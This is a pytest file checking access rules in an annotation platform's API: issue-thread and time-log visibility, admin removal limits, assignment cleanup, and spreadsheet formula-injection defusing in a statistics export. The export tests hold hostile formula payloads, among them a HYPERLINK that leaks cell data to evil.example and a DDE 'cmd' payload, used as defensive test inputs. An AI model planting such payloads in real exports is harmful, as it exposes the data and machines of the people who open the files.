"""Access rules at the edges of the API: who may see and do what.

- A sample's issue threads and its per-person time log are open only to the
  people working on the sample, and an annotator sees only their own part.
- An admin cannot remove a fellow admin, just as they cannot demote one.
- Someone removed from an organization loses their assignments to its
  samples, and the samples leave their own listing.
- A status change is judged against the status found under the lock, so it is
  applied to the transition that was checked.
- A name starting with "=" does not become a formula in the statistics export.
"""

import pytest
import pytest_asyncio

from src.models.sample import Sample, SampleStatus
from src.services import sample_service
from src.services.statistics_export_service import _csv, spreadsheet_safe
from tests.helpers import finish_annotating


@pytest_asyncio.fixture
async def scene(project, make_user, add_member):
    """The owner (a manager), two annotators and a reviewer on one sample, plus
    a member of the organization with no role on that sample."""
    a1 = await make_user("Ann One")
    a2 = await make_user("Ann Two")
    rev = await make_user("Rev")
    bystander = await make_user("Bystander")
    for u in (a1, a2, rev, bystander):
        await add_member(project["owner"], project["org"]["slug"], u, "annotator")
    sid = project["sample"]["id"]
    r = await project["owner"].put(
        f"/api/samples/{sid}/assignments",
        {"annotator_ids": [a1.id, a2.id], "reviewer_ids": [rev.id]},
    )
    assert r.status_code == 200, r.text
    return {**project, "a1": a1, "a2": a2, "rev": rev, "bystander": bystander, "sid": sid}


async def _member_id(owner, org_slug: str, user_id: str) -> str:
    org = (await owner.get(f"/api/organizations/{org_slug}")).json()
    return next(m["id"] for m in org["members"] if m["user_id"] == user_id)


# ── Issue threads belong to the people working on the sample ──


async def test_a_member_with_no_role_on_a_sample_cannot_reach_its_reviews(scene):
    sid, bystander = scene["sid"], scene["bystander"]
    issue = await scene["rev"].post(
        "/api/reviews", {"sample_id": sid, "text": "Left edge is off", "frame_number": 3}
    )
    assert issue.status_code == 201, issue.text
    rid = issue.json()["id"]

    assert (await bystander.get(f"/api/reviews?sample_id={sid}")).status_code == 403
    assert (await bystander.get(f"/api/reviews/{rid}")).status_code == 403
    assert (
        await bystander.post(f"/api/reviews/{rid}/comments", {"text": "me too"})
    ).status_code == 403
    assert (
        await bystander.post("/api/reviews", {"sample_id": sid, "text": "drive-by"})
    ).status_code == 403


async def test_a_member_with_no_role_cannot_read_a_sample_through_its_status(scene):
    # Asking for the status the sample already has would return it whole.
    sample = await scene["owner"].get(f"/api/samples/{scene['sid']}")
    status = sample.json()["status"]
    r = await scene["bystander"].put(f"/api/samples/{scene['sid']}/status", {"status": status})
    assert r.status_code == 403, r.text
    assert "assignments" not in r.text


async def test_everyone_with_a_role_on_the_sample_still_can(scene):
    sid = scene["sid"]
    for actor in (scene["a1"], scene["rev"], scene["owner"]):
        assert (await actor.get(f"/api/reviews?sample_id={sid}")).status_code == 200
        r = await actor.post("/api/reviews", {"sample_id": sid, "text": "noted"})
        assert r.status_code == 201, r.text


async def test_annotators_do_not_see_each_others_issues(scene):
    """Issues are kept apart as annotations are: an annotator sees their own
    and those of the sample's reviewers and managers, not a colleague's, nor
    a colleague's comments in a reviewer's thread."""
    sid, a1, a2, rev = scene["sid"], scene["a1"], scene["a2"], scene["rev"]
    mine = (await a1.post("/api/reviews", {"sample_id": sid, "text": "my doubt"})).json()
    asked = (await rev.post("/api/reviews", {"sample_id": sid, "text": "fix the hand"})).json()
    r = await a1.post(f"/api/reviews/{asked['id']}/comments", {"text": "on it"})
    assert r.status_code == 201, r.text

    seen = (await a2.get(f"/api/reviews?sample_id={sid}")).json()
    assert [x["id"] for x in seen] == [asked["id"]]
    assert {c["text"] for c in seen[0]["comments"]} == {"fix the hand"}
    # The colleague's issue does not exist for them.
    url = f"/api/reviews/{mine['id']}"
    assert (await a2.get(url)).status_code == 404
    assert (await a2.post(f"{url}/comments", {"text": "x"})).status_code == 404
    assert (await a2.put(f"{url}/resolve", {"resolved": True})).status_code == 404
    assert (await a2.delete(url)).status_code == 404
    # Nor in the sample's count of open issues.
    assert (await a2.get(f"/api/samples/{sid}")).json()["issue_count"] == 1
    assert (await a1.get(f"/api/samples/{sid}")).json()["issue_count"] == 2

    # The reviewer and the manager see everything.
    for actor in (rev, scene["owner"]):
        every = (await actor.get(f"/api/reviews?sample_id={sid}")).json()
        assert {x["id"] for x in every} == {mine["id"], asked["id"]}
        thread = next(x for x in every if x["id"] == asked["id"])
        assert {c["text"] for c in thread["comments"]} == {"fix the hand", "on it"}


async def test_a_manager_annotating_the_sample_gets_only_their_issue_count_on_a_rename(scene):
    """A manager assigned to annotate the sample works blind like any annotator,
    so renaming it answers with the count of the issues they can see."""
    sid, owner, a1, rev = scene["sid"], scene["owner"], scene["a1"], scene["rev"]
    r = await owner.put(
        f"/api/samples/{sid}/assignments",
        {"annotator_ids": [a1.id, scene["a2"].id, owner.id], "reviewer_ids": [rev.id]},
    )
    assert r.status_code == 200, r.text
    assert (
        await a1.post("/api/reviews", {"sample_id": sid, "text": "my doubt"})
    ).status_code == 201
    assert (await rev.post("/api/reviews", {"sample_id": sid, "text": "fix it"})).status_code == 201
    renamed = await owner.patch(f"/api/samples/{sid}", {"name": "Renamed"})
    assert renamed.status_code == 200, renamed.text
    assert renamed.json()["issue_count"] == 1
    assert (await owner.get(f"/api/samples/{sid}")).json()["issue_count"] == 1


# ── A colleague's time and position are for reviewers and managers ──


async def test_an_annotator_sees_only_their_own_row_of_the_time_log(scene):
    """The full log names each co-annotator, how long they have spent and the
    frame they are on, which blind annotation keeps from the other annotators."""
    sid, a1, a2 = scene["sid"], scene["a1"], scene["a2"]
    for actor, seconds, frame in ((a1, 30, 5), (a2, 60, 40)):
        r = await actor.put(
            f"/api/samples/{sid}/time", {"time_spent_seconds": seconds, "last_frame": frame}
        )
        assert r.status_code == 200, r.text

    mine = (await a1.get(f"/api/samples/{sid}/time-logs")).json()
    assert [(row["user_id"], row["seconds"]) for row in mine] == [(a1.id, 30)]

    for privileged in (scene["rev"], scene["owner"]):
        rows = (await privileged.get(f"/api/samples/{sid}/time-logs")).json()
        assert {row["user_id"] for row in rows} == {a1.id, a2.id}

    assert (await scene["bystander"].get(f"/api/samples/{sid}/time-logs")).status_code == 403


# ── Removal obeys the rank rule, and takes the work with it ──


async def test_an_admin_cannot_remove_a_fellow_admin(project, make_user, add_member):
    """Role changes cannot touch a peer, and neither can removal: otherwise an
    admin could remove every other admin and be the only one left."""
    owner, slug = project["owner"], project["org"]["slug"]
    first = await make_user("Admin One")
    second = await make_user("Admin Two")
    lower = await make_user("Manager")
    await add_member(owner, slug, first, "admin")
    await add_member(owner, slug, second, "admin")
    await add_member(owner, slug, lower, "manager")

    peer = await _member_id(owner, slug, second.id)
    r = await first.delete(f"/api/organizations/{slug}/members/{peer}")
    assert r.status_code == 400
    assert "equal to or higher" in r.json()["detail"]

    # An admin can still remove someone they outrank, and themselves.
    below = await _member_id(owner, slug, lower.id)
    assert (await first.delete(f"/api/organizations/{slug}/members/{below}")).status_code == 204
    me = await _member_id(owner, slug, first.id)
    assert (await first.delete(f"/api/organizations/{slug}/members/{me}")).status_code == 204
    # And the owner outranks everyone.
    assert (await owner.delete(f"/api/organizations/{slug}/members/{peer}")).status_code == 204


async def test_a_removed_member_loses_their_assignments_and_their_listing(scene):
    """Removal deletes the person's assignments as well as the membership row.
    Otherwise they would stay assigned, and their own listing would keep
    showing the samples, with the dataset's name and the names of the people
    still working on them."""
    owner, slug, a1, sid = scene["owner"], scene["org"]["slug"], scene["a1"], scene["sid"]
    assert [s["id"] for s in (await a1.get("/api/samples/mine")).json()] == [sid]

    member = await _member_id(owner, slug, a1.id)
    assert (await owner.delete(f"/api/organizations/{slug}/members/{member}")).status_code == 204

    assert (await a1.get("/api/samples/mine")).json() == []
    assert (await a1.get("/api/samples/mine/enriched")).json() == []
    sample = (await owner.get(f"/api/samples/{sid}")).json()
    assert a1.id not in {entry["user_id"] for entry in sample["assignments"]}
    # The colleague who stayed is untouched.
    assert scene["a2"].id in {entry["user_id"] for entry in sample["assignments"]}


# ── The role rule is applied to the status the lock finds ──


async def test_a_status_change_is_judged_against_the_status_found_under_the_lock(scene, db_session):
    """The route checks the caller's role against the status it read, but
    another transition can land before the lock is taken, so the service checks
    again against the status it finds under the lock. Here the annotator is
    allowed completed -> in_progress; by the time of the lock the sample is
    under review, and review -> in_progress is the reviewer's to make."""
    sid, owner = scene["sid"], scene["owner"]
    await finish_annotating(sid)
    for status in ("in_progress", "completed"):
        r = await owner.put(f"/api/samples/{sid}/status", {"status": status})
        assert r.status_code == 200, r.text
    # Read while `completed`, as the route reads it before taking the lock ...
    sample = await db_session.get(Sample, sid)
    assert sample.status == SampleStatus.completed
    # ... and moved on by someone else before the lock is taken.
    r = await owner.put(f"/api/samples/{sid}/status", {"status": "review"})
    assert r.status_code == 200, r.text
    with pytest.raises(PermissionError):
        await sample_service.update_sample_status(
            db_session,
            sample,
            SampleStatus.in_progress,
            user_id=None,
            permitted={("completed", "in_progress")},
        )
    await db_session.rollback()


# ── The statistics export never contains a formula ──


@pytest.mark.parametrize(
    "cell",
    [
        '=HYPERLINK("https://evil.example/?"&A2,"open")',
        "+1+1",
        "-2+3",
        "@SUM(A1)",
        "  =1+1",
        "\t=1",
    ],
)
async def test_a_text_cell_that_a_spreadsheet_would_evaluate_is_defused(cell):
    assert spreadsheet_safe(cell) == "'" + cell


@pytest.mark.parametrize(
    ("cell", "safe"),
    [
        ("Bob;=2+3;", "Bob;'=2+3;"),
        ("a; @SUM(A1)", "a;' @SUM(A1)"),
        ("=1;-2", "'=1;'-2"),
        ("x;\t=1", "x;'\t=1"),
    ],
)
async def test_a_formula_after_a_semicolon_is_defused(cell, safe):
    """Excel in a ";" language splits the cell there, so the rest would be evaluated."""
    assert spreadsheet_safe(cell) == safe


async def test_a_semicolon_before_plain_text_is_left_alone():
    assert spreadsheet_safe("Smith; Jones") == "Smith; Jones"


async def test_ordinary_cells_and_numbers_are_left_alone():
    assert spreadsheet_safe("Dr. Jane Smith") == "Dr. Jane Smith"
    assert spreadsheet_safe("") == ""
    assert spreadsheet_safe(-12.5) == -12.5  # a negative figure stays a number
    assert spreadsheet_safe(None) is None
    out = _csv(["name", "hours"], [["=cmd|' /C calc'!A0", -1.5], ["Ann", 2]])
    assert out.splitlines()[1].startswith("'=cmd")
    assert out.splitlines()[2] == "Ann,2"


async def test_a_formula_in_a_profile_name_reaches_the_export_defused(scene):
    """End to end: any member can rename themselves; a manager opens the export."""
    import io
    import zipfile

    a1, owner = scene["a1"], scene["owner"]
    r = await a1.patch("/api/auth/me", {"full_name": '=HYPERLINK("https://evil.example","x")'})
    assert r.status_code == 200, r.text

    export = await owner.get(f"/api/exports/statistics?organization_id={scene['org']['id']}")
    assert export.status_code == 200, export.text
    with zipfile.ZipFile(io.BytesIO(export.content)) as zf:
        members = zf.read("members.csv").decode()
    assert "'=HYPERLINK" in members
    assert "\n=HYPERLINK" not in members
    assert ",=HYPERLINK" not in members


# ── Input bounds: a value past its limit is refused with 422 ──


async def test_an_oversized_workspace_description_is_a_422(project):
    r = await project["owner"].post(
        f"/api/workspaces?organization_id={project['org']['id']}",
        {"name": "Big", "slug": "big-ws", "description": "x" * 2001},
    )
    assert r.status_code == 422
